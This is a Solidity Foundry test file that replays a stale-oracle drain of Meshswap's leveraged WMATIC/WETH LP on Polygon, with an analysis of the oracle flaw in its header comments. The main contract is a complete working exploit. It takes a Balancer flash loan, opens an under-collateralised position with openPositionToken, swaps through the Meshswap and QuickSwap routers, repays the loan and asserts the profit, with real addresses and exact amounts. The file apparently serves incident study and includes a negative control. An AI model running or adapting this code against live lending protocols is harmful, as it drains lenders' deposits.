// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// Meshswap leveraged-LP stale-oracle drain PoC (Polygon, 2026-12-16). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive.
// Every protocol call is a typed call on the real Polygon contracts in the snapshot: the
// Balancer flash loan, the Meshswap leveraged-LP openPositionToken, the Meshswap and QuickSwap
// routers. The exploit path uses no deal; only the negative control deals its benign capital.
//
// @KeyInfo - Total Lost : ~2K USD (WETH lending pool: 13.03 WETH lent against LP worth less than the debt; attacker +1.4345 WETH over two txs)
// Attacker : https://polygonscan.com/address/0xaf3128cd45aaf23a4bd29cfe7251765d442a0611
// Attack Contract : https://polygonscan.com/address/0xd68e108918da255417703a7b00ac7e583c8aea34 (tx 2; created inside the attack tx)
// Vulnerable Contract : https://polygonscan.com/address/0xe5f58007b15cfbc03be9b3a789c1903772a6f467 (Meshswap leveraged WMATIC/WETH LP, openPositionToken)
// Price oracle : https://polygonscan.com/address/0x036bcd70fba687969934c1014e5919fed2f7e977 (unverified; stale WMATIC/WETH prices)
// Victim : https://polygonscan.com/address/0x865824c7ddf5a7486fe048bbba2425d9c1f4903d (Meshswap WETH SinglePool, the lenders)
// Attack Tx : https://polygonscan.com/tx/0x7768fb4c5398a9c8fc0e3010e434d06b36e52cacb2f073eae2e4dae9f2030e0d (replayed here: borrows 11.03 WETH, +1.1899 WETH)
//
// @Analysis
// openPositionToken(amount0, amount1, borrow0, borrow1, minLp) takes the caller's WMATIC and WETH, borrows more from the
// lending pools, turns everything into WMATIC/WETH LP inside the Meshswap pair (swapping the surplus token through that
// same pair with a minimum output of 1), then checks the position's health with the protocol's price oracle. The oracle's
// WMATIC and WETH prices are stored values last written on 2025-07-01: WMATIC 0.1873 USD and WETH 2,483.73 USD, while
// Chainlink at the attack block says 0.0576 and 1,406.44. The LP price is 2*sqrt(reserve0*reserve1*price0*price1)/supply,
// so the collateral is overvalued 2.40x while the WETH debt is only 1.77x: the health check accepts a position whose LP
// is really worth less than its debt. The attacker opens a WETH-heavy position (the contract's own swap + add leaves the
// tiny pair far from market), then sells WMATIC into the pair and takes the surplus WETH out. The position is abandoned;
// by the stale oracle it still looks healthy so nothing liquidates it, and the un-repaid borrowed WETH is the profit.
// testExploit replays tx 2 (block 99,128,162) on a fork one block before it: a Balancer flash loan of 110,575.57 WMATIC +
// 5.8 WETH; openPositionToken deposits 21,570 WMATIC + 5.8 WETH and borrows 11.03 WETH; sell 89,005.57 WMATIC into the
// Meshswap pair; sell 4.758070694086702743 WETH on QuickSwap for the WMATIC to repay; repay both loans. Profit
// 1,189,896,647,677,290,480 wei WETH (the WETH the attack contract sent to the attacker).

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

interface ILeveragedLp {
    function openPositionToken(uint256 amount0, uint256 amount1, uint256 borrow0, uint256 borrow1, uint256 minLp)
        external;
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

contract Meshswap_exp is Test {
    IERC20 constant WMATIC = IERC20(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270);
    IERC20 constant WETH = IERC20(0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619);
    IRouter constant MESH_ROUTER = IRouter(0x10f4A785F458Bc144e3706575924889954946639);
    IRouter constant QUICK_ROUTER = IRouter(0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff);
    ILeveragedLp constant LEV = ILeveragedLp(0xE5f58007b15cFBC03BE9B3A789c1903772a6F467);
    IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    address constant MESH_PAIR = 0x54e911F419e78d3E286c70D28a52933705069A31; // WMATIC/WETH
    address constant WETH_LENDING = 0x865824C7ddF5a7486fe048bbBa2425D9c1F4903D;

    struct Step {
        uint256 loanWmatic; // Balancer flash loan
        uint256 loanWeth;
        uint256 depositWmatic; // openPositionToken(depositWmatic, loanWeth, 0, borrowWeth, 0)
        uint256 borrowWeth;
        uint256 wethSold; // WETH sold on QuickSwap for the WMATIC to repay
    }

    Step step;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 99_128_161);
        vm.label(address(WMATIC), "WMATIC");
        vm.label(address(WETH), "WETH");
        vm.label(address(LEV), "Meshswap leveraged LP");
        vm.label(MESH_PAIR, "Meshswap WMATIC/WETH pair");
        vm.label(WETH_LENDING, "Meshswap WETH SinglePool");
        vm.label(address(BALANCER), "Balancer Vault");
    }

    // tx 2: the larger of the two attack transactions.
    function testExploit() public {
        step = Step(110_575_570_205_103_150_333_952, 5.8 ether, 21_569_999_999_999_999_475_712, 11.03 ether, 4_758_070_694_086_702_743);
        uint256 profit = run();
        assertEq(profit, 1_189_896_647_677_290_480);
    }

    function run() internal returns (uint256 profit) {
        uint256 before = WETH.balanceOf(address(this));
        uint256 cash = WETH.balanceOf(WETH_LENDING);
        address[] memory tokens = new address[](2);
        (tokens[0], tokens[1]) = (address(WMATIC), address(WETH));
        uint256[] memory amounts = new uint256[](2);
        (amounts[0], amounts[1]) = (step.loanWmatic, step.loanWeth);
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        profit = WETH.balanceOf(address(this)) - before;
        emit log_named_decimal_uint("lending pool WETH cash before", cash, 18);
        emit log_named_decimal_uint("lending pool WETH cash after", WETH.balanceOf(WETH_LENDING), 18);
        emit log_named_decimal_uint("attacker WETH profit", profit, 18);
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory fees, bytes memory)
        external
    {
        require(msg.sender == address(BALANCER));
        // 1. Open the position: deposit part of the WMATIC and all the WETH, borrow WETH from the lending pool.
        //    The stale oracle overvalues the resulting LP, so the health check accepts an under-collateralized loan.
        WMATIC.approve(address(LEV), step.depositWmatic);
        WETH.approve(address(LEV), step.loanWeth);
        LEV.openPositionToken(step.depositWmatic, step.loanWeth, 0, step.borrowWeth, 0);

        // 2. Sell the rest of the WMATIC into the Meshswap pair, which the open left WETH-heavy.
        uint256 wmaticSold = amounts[0] - step.depositWmatic;
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(WMATIC), address(WETH));
        WMATIC.approve(address(MESH_ROUTER), wmaticSold);
        MESH_ROUTER.swapExactTokensForTokens(wmaticSold, 0, path, address(this), block.timestamp);

        // 3. Buy back the borrowed WMATIC on QuickSwap.
        (path[0], path[1]) = (address(WETH), address(WMATIC));
        WETH.approve(address(QUICK_ROUTER), step.wethSold);
        QUICK_ROUTER.swapExactTokensForTokens(step.wethSold, amounts[0], path, address(this), block.timestamp);

        // 4. Repay Balancer.
        WMATIC.transfer(address(BALANCER), amounts[0] + fees[0]);
        WETH.transfer(address(BALANCER), amounts[1] + fees[1]);
    }

    // Negative control: the SAME entry (deal the flash-loan capital, sell WMATIC into the Meshswap pair, sell WETH on
    // QuickSwap) but WITHOUT the openPositionToken step that borrows WETH against the stale-oracle-overvalued LP. With no
    // borrowed WETH to extract, the pair/swap round trip only pays fees and gets at most the pair's tiny WETH reserve, so
    // it loses money. This isolates the leveraged borrow as the sole source of the attacker's gain. Cheat-OK: the capital
    // is dealt instead of flash-borrowed because the benign path has nothing to repay a flash loan with.
    function testControl_NoLeverageNoProfit() public {
        step = Step(110_575_570_205_103_150_333_952, 5.8 ether, 21_569_999_999_999_999_475_712, 11.03 ether, 4_758_070_694_086_702_743);
        deal(address(WMATIC), address(this), step.loanWmatic);
        deal(address(WETH), address(this), step.loanWeth);
        uint256 beforeWeth = WETH.balanceOf(address(this));

        uint256 wmaticSold = step.loanWmatic - step.depositWmatic;
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(WMATIC), address(WETH));
        WMATIC.approve(address(MESH_ROUTER), wmaticSold);
        MESH_ROUTER.swapExactTokensForTokens(wmaticSold, 0, path, address(this), block.timestamp);

        (path[0], path[1]) = (address(WETH), address(WMATIC));
        WETH.approve(address(QUICK_ROUTER), step.wethSold);
        QUICK_ROUTER.swapExactTokensForTokens(step.wethSold, 0, path, address(this), block.timestamp);

        int256 net = int256(WETH.balanceOf(address(this))) - int256(beforeWeth);
        emit log_named_decimal_int("control net WETH (no openPositionToken)", net, 18);
        assertLt(net, 0);
    }
}
